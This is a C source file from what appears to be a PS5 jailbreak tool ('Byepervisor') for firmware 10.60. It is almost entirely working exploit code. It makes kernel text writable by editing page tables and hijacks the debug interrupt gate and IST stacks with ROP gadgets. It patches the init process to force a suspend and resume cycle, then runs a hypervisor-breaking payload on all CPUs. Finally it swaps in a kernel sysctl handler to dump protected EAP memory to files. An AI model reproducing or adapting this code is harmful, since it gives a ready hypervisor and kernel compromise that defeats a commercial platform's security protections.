// 10.60 GameOS-return carrier. Layout and 16-CPU IST fallbacks follow
// ps5-linux-loader/source/hv_defeat_1160.c (GPL-3.0); no Linux takeover hooks.
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <stdlib.h>
#include <pthread.h>
#include <unistd.h>
#include <sys/syscall.h>
#include <sys/sysctl.h>
#include <ps5/kernel.h>
#include "kdlsym.h"
#include "khook.h"
#include "paging.h"
#include "util.h"
extern unsigned char break_hv[];
extern unsigned int break_hv_len;
extern unsigned char eap_dump_handler_start[];
extern unsigned char eap_dump_handler_end[];
extern int send_1060_result(const char *result);
int sceSystemStateMgrEnterStandby(void);

#define MINI_SYSCORE_REPEAT_CHECK_VA 0x401915ULL
#define MINI_SYSCORE_REPEAT_BRANCH_OFFSET 12U

#define NCPU 16
#define AP_PA 0x3ffff000ULL
#define CAVE_ORACLE 0x440ULL
#define CAVE_FALLBACK 0x1400ULL
#define CAVE_SOURCE 0x2800ULL
#define CAVE_SAVE 0x3000ULL
#define CAVE_STASH 0x3400ULL
#define CAVE_STATE 0x3000ULL
#define STATE_ARMED 0x493950524f444152ULL
#define AP_MODE 0x313631312d504142ULL
#define MARK_ENTERED 0x454e544552454431ULL
#define MARK_STRIKE 0x31454b4952545356ULL
#define MARK_DONE 0x444f4e452d415031ULL
#define CHAIN_MARK 0x434841494e2d3031ULL
#define TSS_SLOT(base, cpu) ((base) + (uint64_t)(cpu) * 0x68 + 0x4c)
#define EAP_LAYOUT_OID_OFFSET 0x2bdb100ULL
#define EAP_LAYOUT_ARG2_OFFSET (EAP_LAYOUT_OID_OFFSET + 0x20ULL)
#define EAP_LAYOUT_HANDLER_OFFSET 0xd84320ULL
#define EAP_LAYOUT_HANDLER_SIZE 0x8dU
#define EAP_MALLOC_OFFSET 0xc04a50ULL
#define EAP_FREE_OFFSET 0xc04cf0ULL
#define EAP_MALLOC_TYPE_OFFSET 0x2bdb030ULL
#define EAP_VSC_READ_OFFSET 0x4e5b50ULL
#define EAP_SYSCTL_OPAQUE_OFFSET 0x67de50ULL
#define EAP_DUMP_CHUNK 0x10000U
#define EAP_KERNEL_SIZE 0x1000000U
#define EAP_DATA_SIZE 0x2000000U


static char g_arm_report[512];
static char g_resume_report[512];

static void *send_arm_report_thread(void *unused)
{
  (void)unused;
  if (send_1060_result(g_arm_report) != 0)
    printf("10.60 arm result listener was not collected before suspend\n");
  return NULL;
}

static void send_arm_report_async(const char *report)
{
  pthread_t thread;

  snprintf(g_arm_report, sizeof(g_arm_report), "%s", report);
  if (pthread_create(&thread, NULL, send_arm_report_thread, NULL) == 0)
    pthread_detach(thread);
  else
    printf("10.60 could not start async arm-report thread\n");
}

const char *hv1060_result_detail(void)
{
  return g_resume_report;
}




static int readq(uint64_t va, uint64_t *out);

static int process_va_to_pa(uint64_t proc, uint64_t va, uint64_t *pa)
{
  static const int shifts[] = { 39, 30, 21, 12 };
  uint64_t vmspace, pmap, table, entry;

  if (!proc || readq(proc + KERNEL_OFFSET_PROC_P_VMSPACE, &vmspace) ||
      !vmspace || readq(vmspace + KERNEL_OFFSET_VMSPACE_VM_PMAP, &pmap) ||
      !pmap || readq(pmap + KERNEL_OFFSET_PMAP_PM_PML4, &table) || !table)
    return -1;

  for (int level = 0; level < 4; ++level) {
    uint64_t entry_addr = table + (((va >> shifts[level]) & 0x1ff) * 8);

    if (readq(entry_addr, &entry) || !(entry & 1))
      return -1;
    if (level == 1 && (entry & 0x80)) {
      *pa = (entry & 0x000fffffc0000000ULL) | (va & 0x3fffffff);
      return 0;
    }
    if (level == 2 && (entry & 0x80)) {
      *pa = (entry & 0x000fffffffe00000ULL) | (va & 0x1fffff);
      return 0;
    }
    if (level == 3) {
      *pa = (entry & 0x000ffffffffff000ULL) | (va & 0xfff);
      return 0;
    }
    table = kdldmap(entry & 0x000ffffffffff000ULL);
    if (!table)
      return -1;
  }
  return -1;
}

static int patch_mini_syscore_repeat_suspend(uint64_t *patch_pa)
{
  static const uint8_t signature[] = {
      0xbf, 0x3e, 0x00, 0x00, 0x00, 0xe8, 0xa1,
      0x59, 0x02, 0x00, 0x85, 0xc0, 0x74, 0x11,
  };
  uint64_t proc = kernel_get_proc(1);
  uint64_t pa;
  uint8_t actual[sizeof(signature)];
  uint8_t branch = 0xeb, verify = 0;

  *patch_pa = 0;
  if (!proc) {
    printf("10.60 auto-wake: PID 1 proc unavailable\n");
    return -1;
  }
  if (process_va_to_pa(proc, MINI_SYSCORE_REPEAT_CHECK_VA, &pa) != 0) {
    printf("10.60 auto-wake: PID 1 mini-syscore VA translation failed\n");
    return -2;
  }
  if (kernel_copyout(kdldmap(pa), actual, sizeof(actual)) != 0) {
    printf("10.60 auto-wake: PID 1 mini-syscore signature read failed\n");
    return -3;
  }
  if (memcmp(actual, signature, sizeof(signature)) != 0) {
    printf("10.60 auto-wake: PID 1 signature mismatch: "
           "%02x%02x%02x%02x %02x%02x%02x%02x "
           "%02x%02x%02x%02x%02x%02x\n",
           actual[0], actual[1], actual[2], actual[3],
           actual[4], actual[5], actual[6], actual[7],
           actual[8], actual[9], actual[10], actual[11],
           actual[12], actual[13]);
    return -4;
  }

  pa += MINI_SYSCORE_REPEAT_BRANCH_OFFSET;
  if (kernel_copyin(&branch, kdldmap(pa), sizeof(branch)) != 0 ||
      kernel_copyout(kdldmap(pa), &verify, sizeof(verify)) != 0 ||
      verify != branch)
    return -5;

  *patch_pa = pa;
  printf("10.60 auto-wake: patched mini-syscore PID 1 branch=%lx\n", pa);
  return 0;
}

static int restore_mini_syscore_repeat_suspend(uint64_t patch_pa)
{
  uint8_t current = 0, branch = 0x74, verify = 0;
  uint64_t va;

  if (!patch_pa)
    return -1;
  va = kdldmap(patch_pa);
  if (!va || kernel_copyout(va, &current, sizeof(current)) != 0 ||
      current != 0xeb ||
      kernel_copyin(&branch, va, sizeof(branch)) != 0 ||
      kernel_copyout(va, &verify, sizeof(verify)) != 0 ||
      verify != branch)
    return -1;
  printf("10.60 auto-wake: restored mini-syscore repeat branch\n");
  return 0;
}


static int readk(uint64_t va, void *out, size_t len)
{
  return kernel_copyout(va, out, len);
}
static int writek(uint64_t va, const void *in, size_t len)
{
  return kernel_copyin(in, va, len);
}
static int readq(uint64_t va, uint64_t *out)
{
  return readk(va, out, sizeof(*out));
}
static int writeq(uint64_t va, uint64_t value)
{
  return writek(va, &value, sizeof(value));
}
static int checked_write(uint64_t va, const void *data, size_t len)
{
  uint8_t verify[0x400];
  if (len > sizeof(verify) || writek(va, data, len) ||
      readk(va, verify, len))
    return -1;
  return memcmp(verify, data, len) ? -1 : 0;
}
static int checked_q(uint64_t va, uint64_t value)
{
  uint64_t actual;
  return writeq(va, value) || readq(va, &actual) || actual != value ? -1 : 0;
}

static int patch_eap_handler(uint8_t *handler, size_t handler_size,
                             uint64_t handler_address)
{
  static const struct {
    uint32_t marker;
    uint64_t target;
  } patches[] = {
    {0x11111111U, EAP_MALLOC_OFFSET},
    {0x22222222U, EAP_VSC_READ_OFFSET},
    {0x33333333U, EAP_SYSCTL_OPAQUE_OFFSET},
    {0x44444444U, EAP_FREE_OFFSET},
    {0x55555555U, EAP_MALLOC_TYPE_OFFSET},
    {0x66666666U, EAP_MALLOC_TYPE_OFFSET},
  };

  for (size_t patch = 0; patch < sizeof(patches) / sizeof(patches[0]);
       ++patch) {
    unsigned matches = 0;
    for (size_t offset = 0; offset + sizeof(uint32_t) <= handler_size;
         ++offset) {
      uint32_t value;
      int64_t displacement;
      int32_t relative;

      memcpy(&value, handler + offset, sizeof(value));
      if (value != patches[patch].marker)
        continue;
      displacement = (int64_t)ktext(patches[patch].target) -
                     (int64_t)(handler_address + offset + sizeof(uint32_t));
      relative = (int32_t)displacement;
      if ((int64_t)relative != displacement)
        return -1;
      memcpy(handler + offset, &relative, sizeof(relative));
      ++matches;
    }
    if (matches != 1)
      return -1;
  }
  return 0;
}

static int dump_eap_region(const char *path, uint32_t address, uint32_t size)
{
  uint8_t *buffer = malloc(EAP_DUMP_CHUNK);
  FILE *output = NULL;
  int result = -1;

  if (!buffer || (size % EAP_DUMP_CHUNK) != 0)
    goto out;
  output = fopen(path, "wb");
  if (!output)
    goto out;
  for (uint32_t offset = 0; offset < size; offset += EAP_DUMP_CHUNK) {
    size_t output_size = EAP_DUMP_CHUNK;
    uint64_t source = (uint64_t)address + offset;

    if (checked_q(ktext(EAP_LAYOUT_ARG2_OFFSET), source) ||
        sysctlbyname("hw.fcram.eap_layout", buffer, &output_size, NULL, 0) ||
        output_size != EAP_DUMP_CHUNK ||
        fwrite(buffer, 1, EAP_DUMP_CHUNK, output) != EAP_DUMP_CHUNK)
      goto out;
  }
  if (fflush(output) || fsync(fileno(output)))
    goto out;
  result = 0;
out:
  if (output)
    fclose(output);
  free(buffer);
  return result;
}

static int dump_eap_fcram(void)
{
  uint32_t layout[4];
  size_t layout_size = sizeof(layout);
  uint8_t original[EAP_LAYOUT_HANDLER_SIZE];
  uint8_t replacement[EAP_LAYOUT_HANDLER_SIZE] = {0};
  uint64_t original_arg2;
  uint64_t handler_address = ktext(EAP_LAYOUT_HANDLER_OFFSET);
  size_t replacement_size =
      (size_t)(eap_dump_handler_end - eap_dump_handler_start);
  int kernel_result = -1, data_result = -1, restore_result;

  if (sysctlbyname("hw.fcram.eap_layout", layout, &layout_size, NULL, 0) ||
      layout_size != sizeof(layout) ||
      layout[1] != EAP_KERNEL_SIZE || layout[3] != EAP_DATA_SIZE ||
      (layout[0] & 0x1ffU) || (layout[2] & 0x1ffU) ||
      replacement_size > sizeof(replacement) ||
      readk(handler_address, original, sizeof(original)) ||
      readq(ktext(EAP_LAYOUT_ARG2_OFFSET), &original_arg2))
    return -1;
  memcpy(replacement, eap_dump_handler_start, replacement_size);
  if (patch_eap_handler(replacement, replacement_size, handler_address))
    return -1;
  if (checked_write(handler_address, replacement, replacement_size)) {
    (void)checked_write(handler_address, original, sizeof(original));
    return -1;
  }

  kernel_result =
      dump_eap_region("/data/eap_kernel_fcram.bin", layout[0], layout[1]);
  data_result =
      dump_eap_region("/data/eap_data_fcram.bin", layout[2], layout[3]);

  restore_result = checked_write(handler_address, original, sizeof(original));
  restore_result |= checked_q(ktext(EAP_LAYOUT_ARG2_OFFSET), original_arg2);
  snprintf(g_resume_report, sizeof(g_resume_report),
           "eapdump=%d/%d restore=%d layout=%08x+%08x,%08x+%08x",
           kernel_result, data_result, restore_result,
           layout[0], layout[1], layout[2], layout[3]);
  return kernel_result || data_result || restore_result ? -1 : 0;
}



// Walk the live kernel CR3 directly: the SDK's 13.x recursive-map globals
// are not supplied by the 10.60 offset table.
static int make_ap_executable(uint64_t cr3, uint64_t dmap)
{
  uint64_t table = cr3;
  const uint64_t va = dmap + AP_PA;
  for (int level = 0; level < 4; ++level) {
    uint64_t entry, addr = dmap + (table & 0x000ffffffffff000ULL) +
                           (((va >> (39 - level * 9)) & 0x1ff) * 8);
    if (readq(addr, &entry) || !(entry & 1))
      return -1;
    if (entry & (1ULL << 63)) {
      entry &= ~(1ULL << 63);
      if (checked_q(addr, entry))
        return -1;
    }
    if ((level == 1 || level == 2) && (entry & 0x80))
      return 0;
    if (level == 3)
      return 0;
    table = entry;
  }
  return -1;
}

static int enable_kernel_text_writes(uint64_t cr3, uint64_t dmap)
{
  const uint64_t end = KERNEL_ADDRESS_DATA_BASE;
  uint64_t va = ktext(0);

  if (!va || end <= va)
    return -1;

  while (va < end) {
    uint64_t entry, table = cr3;

    // Resolve the PML4E and PDPTE, then retain the PDE address so one walk
    // covers every 4 KiB page in this 2 MiB region.
    for (int level = 0; level < 2; ++level) {
      uint64_t entry_addr =
          dmap + (table & 0x000ffffffffff000ULL) +
          (((va >> (39 - level * 9)) & 0x1ff) * 8);
      if (readq(entry_addr, &entry) || !(entry & 1) ||
          (level == 1 && (entry & 0x80)))
        return -1;
      table = entry;
    }

    uint64_t pde_addr =
        dmap + (table & 0x000ffffffffff000ULL) +
        (((va >> 21) & 0x1ff) * 8);
    uint64_t pde;
    if (readq(pde_addr, &pde) || !(pde & 1))
      return -1;

    uint64_t writable_pde = pde;
    CLEAR_PDE_BIT(writable_pde, XOTEXT);
    SET_PDE_BIT(writable_pde, RW);
    if (writable_pde != pde && checked_q(pde_addr, writable_pde))
      return -1;

    uint64_t region_end = (va + 0x200000) & ~0x1fffffULL;
    if (region_end > end)
      region_end = end;
    if (pde & 0x80) {
      va = region_end;
      continue;
    }

    uint64_t pt = pde & 0x000ffffffffff000ULL;
    while (va < region_end) {
      uint64_t pte_addr = dmap + pt + (((va >> 12) & 0x1ff) * 8);
      uint64_t pte;
      if (readq(pte_addr, &pte) || !(pte & 1))
        return -1;
      uint64_t writable_pte = pte;
      CLEAR_PDE_BIT(writable_pte, XOTEXT);
      SET_PDE_BIT(writable_pte, RW);
      if (writable_pte != pte && checked_q(pte_addr, writable_pte))
        return -1;
      va += 0x1000;
    }
  }
  return 0;
}


static int restore_ists(uint64_t tss, const uint64_t saved[NCPU])
{
  int failed = 0;
  for (int i = 0; i < NCPU; ++i)
    failed |= writeq(TSS_SLOT(tss, i), saved[i]) != 0;
  for (int i = 0; i < NCPU; ++i) {
    uint64_t actual;
    failed |= readq(TSS_SLOT(tss, i), &actual) != 0 || actual != saved[i];
  }
  return failed ? -1 : 0;
}

static int validate_tss(uint64_t tss, int db_ist, uint64_t saved[NCPU])
{
  uint64_t rsp[NCPU], db_stack[NCPU];
  for (int cpu = 0; cpu < NCPU; ++cpu) {
    uint64_t base = tss + (uint64_t)cpu * 0x68;
    if (readq(base + 4, &rsp[cpu]) ||
        readq(base + 0x24 + (db_ist - 1) * 8, &db_stack[cpu]) ||
        readq(TSS_SLOT(tss, cpu), &saved[cpu]) ||
        (rsp[cpu] >> 47) != 0x1ffff || !db_stack[cpu] || saved[cpu])
      return -1;
    for (int prior = 0; prior < cpu; ++prior)
      if (rsp[cpu] == rsp[prior] || db_stack[cpu] == db_stack[prior])
        return -1;
  }
  return 0;
}

static int stage_fallbacks(uint64_t cave)
{
  for (int cpu = 1; cpu < NCPU; ++cpu) {
    uint64_t va = cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100;
    uint8_t chain[0x100] = {0};
    uint64_t iret = kgadget(KERNEL_GADGET_IRETQ);
    uint64_t pop_rsp = kgadget(KERNEL_GADGET_POP_RSP);
    uint64_t trampoline = va + 0x20;
    memcpy(chain + 0x20, &iret, 8);
    memcpy(chain + 0x50, &pop_rsp, 8);
    memcpy(chain + 0x58, &trampoline, 8);
    if (checked_write(va, chain, sizeof(chain)))
      return -1;
  }
  return 0;
}

static int check_results(uint64_t cave, uint64_t tss,
                         const uint64_t saved[NCPU], uint64_t gate_lo,
                         uint64_t gate_hi)
{
  uint64_t result[8], detail[7], gate[2];
  if (readk(cave + CAVE_ORACLE, result, sizeof(result)))
    return -1;
  if (result[3] != MARK_DONE)
    return 0; // not yet resumed / AP still executing
  if (readk(cave + CAVE_STASH, detail, sizeof(detail)) ||
      readk(kdlsym(KERNEL_SYM_IDT_ARRAY) + 16, gate, sizeof(gate)))
    return -1;
  // A failed AP scan still requires IST cleanup. Never restore until the
  // original #DB gate is back, otherwise ordinary debug traps may fault.
  if (gate[0] != gate_lo || gate[1] != gate_hi)
    return -2;
  int cleanup_error = restore_ists(tss, saved);
  if (!cleanup_error)
    cleanup_error = checked_q(cave + CAVE_STATE, 0);
  if (cleanup_error)
    return -3;
  if (result[0] != MARK_ENTERED || result[1] != MARK_STRIKE ||
      result[5] || result[6] != NCPU || result[7] != NCPU ||
      detail[0] || detail[2] != 1 || detail[3] != NCPU ||
      detail[5] != NCPU || detail[6] != NCPU) {
    printf("10.60 AP failed: error=%lu self=%lu targets=%lu written=%lu verified=%lu\n",
           detail[0], detail[2], detail[3], detail[5], detail[6]);
    return -4;
  }
  printf("10.60 AP verified: 16/16 VMCBs; all IST6 slots restored\n");
  notifyf("Byepervisor 10.60: 16/16 VMCBs; all IST6 slots restored");
  return 1;
}

int hv1060_run(void)
{
  uint64_t proc, vmspace, pmap, pml4, cr3, dmap, gate[2], saved[NCPU];
  uint64_t cave = kdlsym(KERNEL_SYM_DATA_CAVE);
  uint64_t tss = kdlsym(KERNEL_SYM_COMMON_TSS);
  uint64_t idt = kdlsym(KERNEL_SYM_IDT_ARRAY);
  uint64_t oracle = cave + CAVE_ORACLE;
  uint64_t state;
  khook_t hook;
  kh_chain_t chain;
  uint8_t chain_buf[0x800], source[0x800] = {0};
  uint64_t armed_gate, armed_ist, expected_gate, pivot;
  uint64_t mini_patch_pa = 0;
  char arm_report[512];
  int mini_patch_rc = -1;
  int db_ist, r, rollback_error;

  if (kernel_get_fw_version() != 0x10600006 ||
      sceKernelGetMainSocId() != 0x840f80 ||
      !cave || !tss || !idt || break_hv_len == 0 ||
      break_hv_len > sizeof(source))
    return -1; // regular retail 10.60 only
  proc = kernel_get_proc(0);
  if (!proc || readq(proc + KERNEL_OFFSET_PROC_P_VMSPACE, &vmspace) ||
      !vmspace || readq(vmspace + 0x1d8, &pmap) || !pmap ||
      readq(pmap + 0x20, &pml4) || readq(pmap + 0x28, &cr3) ||
      !pml4 || !cr3 || (pml4 >> 48) != 0xffff || (cr3 & 0xfff) ||
      cr3 >= 0x1000000000ULL || ((pml4 - cr3) & 0x3fff))
    return -2;
  dmap = pml4 - cr3;
  kdset_dmap_1060(dmap);
  // Mirror the original 13.x carrier's prerequisite for CPU affinity.
  if (kernel_set_ucred_authid(getpid(), 0x4800000000000007ULL))
    return -3;
  if (pin_to_core(0) || get_cpu_core() != 15 ||
      readk(idt + 16, gate, sizeof(gate)) ||
      !(gate[0] & (1ULL << 47)))
    return -3;
  if (readq(cave + CAVE_STATE, &state))
    return -4;
  if (state == STATE_ARMED) {
    // On restart, the gate and IST6 slots may still be hooked. Recover the
    // original values from the verified persistent save block.
    if (readq(cave + CAVE_SAVE + 8, &gate[0]) ||
        readq(cave + CAVE_SAVE + 16, &gate[1]) ||
        readk(cave + CAVE_SAVE + 0x18, saved, sizeof(saved)))
      return -4;
    for (;;) {
      r = check_results(cave, tss, saved, gate[0], gate[1]);
      if (r) {
        if (r == 1)
          (void)dump_eap_fcram();
        return r == 1 ? 0 : r;
      }
      sceKernelSleep(1);
    }
  }
  if (state != 0)
    return -5;
  db_ist = (gate[0] >> 32) & 7;
  // The pivot changes only the gate's low qword. Reject a descriptor whose
  // high half would differ before mutating any kernel state.
  if (db_ist < 1 ||
      gate[1] != (kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET) >> 32) ||
      validate_tss(tss, db_ist, saved))
    return -4;
  if (make_ap_executable(cr3, dmap))
    return -6;
  if (enable_kernel_text_writes(cr3, dmap))
    return -17;
  printf("10.60 kernel text is readable and writable after resume\n");
  memcpy(source, break_hv, break_hv_len);
  if (checked_write(cave + CAVE_SOURCE, source, 0x400) ||
      checked_write(cave + CAVE_SOURCE + 0x400, source + 0x400, 0x400) ||
      stage_fallbacks(cave))
    return -7;
  if (checked_q(oracle, 0) || checked_q(oracle + 0x08, 0) ||
      checked_q(oracle + 0x18, 0) || checked_q(oracle + 0x20, 0))
    return -8;
  for (int i = 0; i < 7; ++i)
    if (checked_q(cave + CAVE_STASH + (uint64_t)i * 8, 0))
      return -8;
  if (kh_init(&hook, readk, writek, ktext(0), cave, 6))
    return -9;
  hook.tss_stride = 0x68;
  hook.oneshot = 1;
  kh_set_tables(&hook, idt, tss);
  kh_set_core(&hook, 0);
  kh_set_hook_target(&hook, kdlsym(KERNEL_SYM_HV_MP_STARTUP_CALL));
  kh_set_resume_rsi(&hook, dmap + AP_PA);
  kh_set_resume_rdx(&hook, cr3);
  kh_chain_init(&chain, chain_buf, sizeof(chain_buf));
  kh_chain_store(&chain, idt + 16, gate[0]);
  kh_chain_store(&chain, oracle + 0x20, CHAIN_MARK);
  kh_chain_memcpy(&chain, dmap + AP_PA, cave + CAVE_SOURCE, 0x800);
  kh_chain_store(&chain, dmap + AP_PA + 0xf00,
                 kdlsym(KERNEL_SYM_MP_STARTUP_INIT_VECTOR));
  kh_chain_store(&chain, dmap + AP_PA + 0xf08, dmap);
  kh_chain_store(&chain, dmap + AP_PA + 0xf10, oracle);
  kh_chain_store(&chain, dmap + AP_PA + 0xf18, 0); // regular retail HV offset
  kh_chain_store(&chain, dmap + AP_PA + 0xf20, cave + CAVE_STASH);
  kh_chain_store(&chain, dmap + AP_PA + 0xf28, dmap + AP_PA);
  kh_chain_store(&chain, dmap + AP_PA + 0xf30, cr3);
  kh_chain_store(&chain, dmap + AP_PA + 0xf38, AP_MODE);
  if (chain.err || checked_q(cave + CAVE_SAVE + 8, gate[0]) ||
      checked_q(cave + CAVE_SAVE + 16, gate[1]))
    return -10;
  for (int i = 0; i < NCPU; ++i)
    if (checked_q(cave + CAVE_SAVE + 0x18 + (uint64_t)i * 8, saved[i]))
      return -10;
  if (checked_q(cave + CAVE_STATE, STATE_ARMED))
    return -10;
  for (int cpu = 1; cpu < NCPU; ++cpu)
    if (checked_q(TSS_SLOT(tss, cpu),
                  cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100 + 0x50)) {
      r = -11;
      goto rollback;
    }
  mini_patch_rc = patch_mini_syscore_repeat_suspend(&mini_patch_pa);
  if (mini_patch_rc != 0) {
    r = -18;
    goto rollback;
  }
  r = kh_install(&hook, &chain);
  if (r) {
    r = -12;
    goto rollback;
  }
  kh_trigger(&hook);
  pivot = kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET);
  expected_gate = (pivot & 0xffff) | (gate[0] & 0xffff0000ULL) |
                  (6ULL << 32) | (0x8eULL << 40) |
                  (((pivot >> 16) & 0xffff) << 48);
  if (readq(idt + 16, &armed_gate) ||
      readq(TSS_SLOT(tss, 0), &armed_ist) ||
      readq(cave + CAVE_STATE, &state)) {
    notifyf("10.60 hook state unreadable; cold reboot required");
    return -14;
  }
  if (armed_gate != expected_gate || armed_ist != cave + 0x240 ||
      state != STATE_ARMED) {
    // With the original gate restored, #DB no longer uses IST6.
    if (armed_gate != gate[0] || restore_ists(tss, saved) ||
        checked_q(cave + CAVE_STATE, 0)) {
      notifyf("10.60 gate/IST mismatch; cold reboot required");
      return -15;
    }
    return -16;
  }
  snprintf(arm_report, sizeof(arm_report),
           "BYEPERVISOR_1060_ARMED gate=%016lx ist6=%016lx state=%016lx mini=%x\n",
           armed_gate, armed_ist, state, mini_patch_rc);
  printf("%s", arm_report);
  send_arm_report_async(arm_report);
  notifyf("Byepervisor 10.60 armed; rest in 3 seconds");

  sleep(3);
  r = sceSystemStateMgrEnterStandby();
  if (r != 0) {
    notifyf("10.60 automatic rest request failed (0x%x); rolling back hook", r);
    goto rollback;
  }
  // EnterStandby queues the transition and returns before physical suspend.
  for (;;) {
    r = check_results(cave, tss, saved, gate[0], gate[1]);
    if (r) {
      if (r == 1)
        (void)dump_eap_fcram();
      printf("10.60 EAP FCRAM dump: %s\n",
             g_resume_report[0] ? g_resume_report : "eapdump=not-run");
      return r == 1 ? 0 : r;
    }
    sceKernelSleep(1);
  }
rollback:
  // kh_install may have changed either half of the gate before reporting
  // failure. Restore the original gate *before* clearing fallback ISTs.
  rollback_error = checked_q(idt + 24, gate[1]);
  rollback_error |= checked_q(idt + 16, gate[0]);
  rollback_error |= restore_ists(tss, saved);
  rollback_error |= checked_q(cave + CAVE_STATE, 0);
  if (mini_patch_pa)
    rollback_error |= restore_mini_syscore_repeat_suspend(mini_patch_pa);
  if (rollback_error) {
    notifyf("10.60 hook rollback failed; cold reboot required");
    return -13;
  }
  return r;
}
